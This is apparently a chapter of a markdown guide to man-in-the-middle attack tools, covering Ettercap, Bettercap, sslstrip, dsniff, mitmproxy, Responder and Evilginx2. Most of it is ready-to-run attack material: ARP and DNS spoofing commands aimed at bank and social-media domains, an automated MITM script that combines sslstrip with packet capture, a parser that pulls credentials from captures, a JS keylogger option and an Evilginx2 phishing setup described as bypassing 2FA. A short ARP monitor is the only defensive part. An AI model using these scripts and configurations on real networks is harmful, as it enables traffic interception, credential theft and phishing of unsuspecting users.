# 🛠️ Tools & Frameworks

Comprehensive guide to MITM attack tools, frameworks, and utilities.

---

## Table of Contents
- [Essential Tools](#essential-tools)
- [Advanced Frameworks](#advanced-frameworks)
- [Supporting Utilities](#supporting-utilities)
- [Custom Scripts](#custom-scripts)
- [Tool Comparison](#tool-comparison)

---

## Essential Tools

### 1. Ettercap
**Purpose**: Comprehensive MITM framework with GUI and CLI

#### Installation
```bash
# Ubuntu/Debian
sudo apt install ettercap-text-only ettercap-graphical

# Kali Linux (pre-installed)
ettercap --version

# From source
git clone https://github.com/Ettercap/ettercap.git
cd ettercap
mkdir build && cd build
cmake ..
make && sudo make install
```

#### Basic Usage
```bash
# Text mode with ARP poisoning
ettercap -T -q -i eth0 -M arp:remote /192.168.1.1// /192.168.1.100//

# Graphical mode
ettercap -G

# With plugin
ettercap -T -q -P dns_spoof -M arp /192.168.1.1// /192.168.1.100//
```

#### Configuration Files
```bash
# Main config
/etc/ettercap/etter.conf

# DNS spoofing hosts
/etc/ettercap/etter.dns

# Filters
/usr/share/ettercap/
```

### 2. Bettercap
**Purpose**: Modern, powerful MITM framework with scripting

#### Installation
```bash
# Pre-built packages
sudo apt install bettercap

# From source
sudo apt install golang git build-essential libpcap-dev libusb-1.0-0-dev libnetfilter-queue-dev
go install github.com/bettercap/bettercap@latest

# Docker
docker pull bettercap/bettercap
docker run -it --privileged --net=host bettercap/bettercap -iface eth0
```

#### Basic Usage
```bash
# Interactive mode
sudo bettercap -iface eth0

# Run caplet
sudo bettercap -iface eth0 -caplet http-req-dump

# Headless with web UI
sudo bettercap -iface eth0 -caplet http-ui
# Access: https://127.0.0.1/ui
```

#### Essential Caplets
```bash
# HTTP request dumping
http-req-dump.cap

# HTTPS proxy
https-proxy.cap

# Credentials sniffer
credentials-sniffer.cap

# DNS spoofing
dns-spoof.cap

# Custom caplet location
~/.bettercap/caplets/
```

### 3. sslstrip
**Purpose**: SSL/TLS downgrade attacks

#### Installation
```bash
# Ubuntu/Debian
sudo apt install sslstrip

# From source
git clone https://github.com/moxie0/sslstrip.git
cd sslstrip
python setup.py install
```

#### Usage
```bash
# Basic SSL stripping
sslstrip -l 8080

# With logging
sslstrip -l 8080 -w sslstrip.log -a

# Monitor log
tail -f sslstrip.log
```

### 4. arpspoof (dsniff)
**Purpose**: ARP cache poisoning

#### Installation
```bash
# Ubuntu/Debian
sudo apt install dsniff

# Kali Linux (pre-installed)
which arpspoof
```

#### Usage
```bash
# Spoof target
arpspoof -i eth0 -t 192.168.1.100 192.168.1.1

# Bidirectional
arpspoof -i eth0 -t 192.168.1.100 -r 192.168.1.1

# Entire subnet
arpspoof -i eth0 192.168.1.1
```

### 5. dnsspoof (dsniff)
**Purpose**: DNS response spoofing

#### Installation
```bash
# Included in dsniff package
sudo apt install dsniff
```

#### Usage
```bash
# Create hosts file
cat > hosts.txt << EOF
192.168.1.50 bank.com
192.168.1.50 *.facebook.com
EOF

# Start spoofing
dnsspoof -i eth0 -f hosts.txt

# Spoof specific domain
dnsspoof -i eth0 'host facebook.com'
```

---

## Advanced Frameworks

### 1. mitmproxy
**Purpose**: Interactive HTTPS proxy with Python scripting

#### Installation
```bash
# Using pip
pip install mitmproxy

# Ubuntu/Debian
sudo apt install mitmproxy

# Docker
docker run --rm -it -p 8080:8080 mitmproxy/mitmproxy
```

#### Modes of Operation
```bash
# Interactive console
mitmproxy

# Web interface
mitmweb

# Dump to stdout
mitmdump

# Transparent mode
mitmproxy --mode transparent --showhost

# With script
mitmproxy -s script.py
```

#### Python Scripting
```python
# modify_response.py
from mitmproxy import http

def response(flow: http.HTTPFlow) -> None:
    if "login" in flow.request.url:
        flow.response.status_code = 200
        flow.response.text = "Modified content"
```

### 2. MITMf (Man-in-the-Middle Framework)
**Purpose**: Modular MITM framework (deprecated but useful)

#### Installation
```bash
# Clone repository
git clone https://github.com/byt3bl33d3r/MITMf.git
cd MITMf

# Install dependencies
pip install -r requirements.txt

# Run
python mitmf.py --help
```

#### Usage
```bash
# ARP spoofing + sslstrip
python mitmf.py -i eth0 --spoof --arp --target 192.168.1.100 --gateway 192.168.1.1 --hsts

# With BeEF integration
python mitmf.py -i eth0 --spoof --arp --target 192.168.1.100 --beef

# JavaScript injection
python mitmf.py -i eth0 --spoof --arp --jskeylogger
```

### 3. Responder
**Purpose**: LLMNR/NBT-NS/MDNS poisoner

#### Installation
```bash
# Clone
git clone https://github.com/lgandx/Responder.git
cd Responder

# Kali Linux (pre-installed)
which responder
```

#### Usage
```bash
# Basic mode
sudo responder -I eth0

# Analyze mode (no poisoning)
sudo responder -I eth0 -A

# With WPAD
sudo responder -I eth0 -wF

# Custom configuration
sudo responder -I eth0 -v -w -F
```

### 4. Evilginx2
**Purpose**: Advanced phishing framework with reverse proxy

#### Installation
```bash
# Install Go
sudo apt install golang-go

# Clone and build
git clone https://github.com/kgretzky/evilginx2.git
cd evilginx2
make
sudo make install
```

#### Usage
```bash
# Start evilginx2
sudo evilginx2

# Configure
config domain example.com
config ip 192.168.1.50

# Setup phishing
phishlets hostname linkedin login.evil.com
phishlets enable linkedin
lures create linkedin
lures get-url 0
```

---

## Supporting Utilities

### 1. Network Mappers

#### Nmap
```bash
# Host discovery
nmap -sn 192.168.1.0/24

# Service detection
nmap -sV -p- 192.168.1.100

# OS detection
sudo nmap -O 192.168.1.100
```

#### netdiscover
```bash
# Passive scanning
sudo netdiscover -i eth0 -p

# Active scanning
sudo netdiscover -i eth0 -r 192.168.1.0/24
```

### 2. Packet Analyzers

#### Wireshark
```bash
# GUI mode
wireshark

# CLI capture
tshark -i eth0 -w capture.pcap

# Filter and analyze
tshark -r capture.pcap -Y "http.request or dns"
```

#### tcpdump
```bash
# Basic capture
sudo tcpdump -i eth0 -w capture.pcap

# With filters
sudo tcpdump -i eth0 'tcp port 80 or tcp port 443'

# Read capture
tcpdump -r capture.pcap -A | less
```

### 3. Traffic Manipulation

#### iptables
```bash
# Redirect HTTP
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080

# Drop specific traffic
iptables -A FORWARD -d 192.168.1.100 -j DROP

# NAT configuration
iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
```

#### nftables
```bash
# Modern replacement for iptables
nft add table ip nat
nft add chain ip nat prerouting { type nat hook prerouting priority 0 \; }
nft add rule ip nat prerouting tcp dport 80 redirect to 8080
```

### 4. Certificate Tools

#### OpenSSL
```bash
# Generate self-signed cert
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes

# View certificate
openssl x509 -in cert.pem -text -noout

# Test connection
openssl s_client -connect example.com:443
```

#### mitmproxy certs
```bash
# Generate mitmproxy CA
~/.mitmproxy/mitmproxy-ca-cert.pem

# Install on client
cp ~/.mitmproxy/mitmproxy-ca-cert.pem /usr/local/share/ca-certificates/
update-ca-certificates
```

---

## Custom Scripts

### ARP Spoofing Monitor
```bash
#!/bin/bash
# arp_monitor.sh - Detect ARP spoofing

INTERFACE="eth0"
LOG_FILE="/var/log/arp_monitor.log"

while true; do
    CURRENT=$(arp -an -i $INTERFACE | sort)
    
    if [ -f /tmp/arp_cache ]; then
        DIFF=$(diff /tmp/arp_cache <(echo "$CURRENT"))
        if [ ! -z "$DIFF" ]; then
            echo "[$(date)] ARP cache changed:" >> $LOG_FILE
            echo "$DIFF" >> $LOG_FILE
            # Send alert
            echo "ARP spoofing detected!" | mail -s "Security Alert" admin@example.com
        fi
    fi
    
    echo "$CURRENT" > /tmp/arp_cache
    sleep 5
done
```

### Automated MITM Setup
```bash
#!/bin/bash
# auto_mitm.sh - Automated MITM attack setup

TARGET="$1"
GATEWAY="$2"
INTERFACE="eth0"

if [ -z "$TARGET" ] || [ -z "$GATEWAY" ]; then
    echo "Usage: $0 <target_ip> <gateway_ip>"
    exit 1
fi

echo "[*] Starting MITM attack"
echo "[*] Target: $TARGET"
echo "[*] Gateway: $GATEWAY"

# Enable IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# Setup iptables
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080
iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-port 8080

# Start sslstrip
sslstrip -l 8080 -w /tmp/sslstrip.log &
SSLSTRIP_PID=$!

# Start ARP spoofing
arpspoof -i $INTERFACE -t $TARGET $GATEWAY &
ARP1_PID=$!
arpspoof -i $INTERFACE -t $GATEWAY $TARGET &
ARP2_PID=$!

# Start packet capture
tcpdump -i $INTERFACE -w /tmp/mitm_capture.pcap &
TCPDUMP_PID=$!

echo "[*] Attack started. Press Ctrl+C to stop."

# Cleanup function
cleanup() {
    echo "\n[*] Stopping attack..."
    kill $SSLSTRIP_PID $ARP1_PID $ARP2_PID $TCPDUMP_PID 2>/dev/null
    
    # Restore ARP
    TARGET_MAC=$(arp -n $TARGET | awk '{print $3}' | tail -1)
    GATEWAY_MAC=$(arp -n $GATEWAY | awk '{print $3}' | tail -1)
    
    for i in {1..5}; do
        arp -s $TARGET $TARGET_MAC
        arp -s $GATEWAY $GATEWAY_MAC
    done
    
    # Flush iptables
    iptables -t nat -F
    
    echo "[*] Cleanup complete"
    exit 0
}

trap cleanup INT
wait
```

### Credential Parser
```python
#!/usr/bin/env python3
# parse_credentials.py - Extract credentials from capture

import re
import sys
from urllib.parse import unquote

def parse_http_post(data):
    """Extract credentials from HTTP POST data"""
    credentials = {}
    
    # Common credential patterns
    patterns = {
        'username': r'(user(?:name)?|login|email)=([^&\s]+)',
        'password': r'(pass(?:word)?|pwd)=([^&\s]+)',
    }
    
    for field, pattern in patterns.items():
        match = re.search(pattern, data, re.IGNORECASE)
        if match:
            credentials[field] = unquote(match.group(2))
    
    return credentials

def parse_capture_file(filename):
    """Parse pcap file for credentials"""
    try:
        with open(filename, 'r', errors='ignore') as f:
            content = f.read()
            
            # Find HTTP POST requests
            posts = re.findall(r'POST.*?\r\n\r\n(.*?)(?=GET|POST|$)', 
                              content, re.DOTALL)
            
            found = []
            for post in posts:
                creds = parse_http_post(post)
                if creds:
                    found.append(creds)
            
            return found
    except Exception as e:
        print(f"Error: {e}")
        return []

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Usage: python3 parse_credentials.py <capture_file>")
        sys.exit(1)
    
    credentials = parse_capture_file(sys.argv[1])
    
    if credentials:
        print("[+] Credentials found:")
        for i, cred in enumerate(credentials, 1):
            print(f"\n[{i}]")
            for key, value in cred.items():
                print(f"  {key}: {value}")
    else:
        print("[-] No credentials found")
```

---

## Tool Comparison

### Feature Matrix

| Tool | ARP Spoof | DNS Spoof | SSL Strip | GUI | Scripting | Difficulty |
|------|-----------|-----------|-----------|-----|-----------|------------|
| Ettercap | ✓ | ✓ | Limited | ✓ | Filters | Medium |
| Bettercap | ✓ | ✓ | ✓ | Web UI | Caplets | Medium |
| sslstrip | ✗ | ✗ | ✓ | ✗ | ✗ | Easy |
| mitmproxy | ✗ | ✗ | ✓ | ✓ | Python | Medium |
| arpspoof | ✓ | ✗ | ✗ | ✗ | ✗ | Easy |
| dnsspoof | ✗ | ✓ | ✗ | ✗ | ✗ | Easy |
| MITMf | ✓ | ✓ | ✓ | ✗ | Plugins | Hard |
| Responder | ✗ | LLMNR | ✗ | ✗ | ✗ | Easy |
| Evilginx2 | ✗ | ✗ | ✓ | CLI | ✗ | Hard |

### Use Case Recommendations

**Quick Testing**
```
Best: arpspoof + sslstrip
Why: Simple, effective, widely available
```

**Comprehensive Assessment**
```
Best: Bettercap or Ettercap
Why: Full-featured, GUI/scripting support
```

**SSL/TLS Analysis**
```
Best: mitmproxy
Why: Best SSL interception, Python scripting
```

**Active Directory Attacks**
```
Best: Responder
Why: Specializes in Windows protocols
```

**Advanced Phishing**
```
Best: Evilginx2
Why: Bypasses 2FA, realistic phishing
```

---

## Installation Script

### Complete Tool Setup
```bash
#!/bin/bash
# install_mitm_tools.sh - Install all MITM tools

echo "[*] Installing MITM attack tools..."

# Update system
sudo apt update

# Essential tools
sudo apt install -y \
    ettercap-text-only \
    ettercap-graphical \
    dsniff \
    iptables \
    net-tools \
    tcpdump \
    wireshark \
    tshark \
    nmap \
    netdiscover

# Python tools
pip3 install --upgrade \
    scapy \
    mitmproxy \
    netfilterqueue

# Install Bettercap
if ! command -v bettercap &> /dev/null; then
    sudo apt install -y golang git build-essential libpcap-dev
    go install github.com/bettercap/bettercap@latest
    sudo cp ~/go/bin/bettercap /usr/local/bin/
fi

# Install sslstrip
pip3 install sslstrip

# Create directories
mkdir -p ~/mitm_tools/{captures,logs,scripts}

echo "[+] Installation complete!"
echo "[*] Tools installed:"
echo "  - Ettercap"
echo "  - Bettercap"
echo "  - dsniff (arpspoof, dnsspoof)"
echo "  - sslstrip"
echo "  - mitmproxy"
echo "  - Wireshark/tshark"
echo "  - tcpdump"
echo "  - Nmap"
echo "  - Scapy"
```

---

## Tool Configuration

### Ettercap Configuration
```bash
# /etc/ettercap/etter.conf

[privs]
ec_uid = 65534
ec_gid = 65534

[mitm]
# Enable SSL dissection
if you use SSL # IMPORTANT: disable to prevent warnings
redir_command_on = "iptables -t nat -A PREROUTING -i %iface -p tcp --dport %port -j REDIRECT --to-port %rport"
redir_command_off = "iptables -t nat -D PREROUTING -i %iface -p tcp --dport %port -j REDIRECT --to-port %rport"

# DNS spoofing file
# /etc/ettercap/etter.dns
microsoft.com A 192.168.1.50
*.microsoft.com A 192.168.1.50
google.com A 192.168.1.50
```

### Bettercap Configuration
```bash
# ~/.bettercap/caplets/custom.cap

# Network discovery
net.probe on

# ARP spoofing
set arp.spoof.targets 192.168.1.0/24
set arp.spoof.internal true
arp.spoof on

# DNS spoofing
set dns.spoof.domains *.com
set dns.spoof.address 192.168.1.50
dns.spoof on

# HTTP proxy with SSL strip
set http.proxy.sslstrip true
set http.proxy.address 0.0.0.0
set http.proxy.port 8080
http.proxy on

# Packet capture
set net.sniff.verbose true
set net.sniff.local true
set net.sniff.output /tmp/capture.pcap
net.sniff on
```

---

## Troubleshooting Tools

### Check Tool Status
```bash
#!/bin/bash
# check_tools.sh

echo "Checking MITM tools installation..."

tools=("ettercap" "arpspoof" "dnsspoof" "sslstrip" "bettercap" "mitmproxy" "tcpdump" "wireshark")

for tool in "${tools[@]}"; do
    if command -v $tool &> /dev/null; then
        echo "✓ $tool: installed"
    else
        echo "✗ $tool: NOT installed"
    fi
done
```

---

[← Back to SSL Stripping](./SSL-Stripping-Attacks.md) | [Next: Detection Methods →](./Detection-Methods.md)
